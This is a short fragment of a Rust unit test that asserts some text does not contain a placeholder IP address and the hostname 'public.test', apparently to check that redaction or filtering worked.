    assert!(!text.contains("203.0.113.9") && !text.contains("public.test"));
}
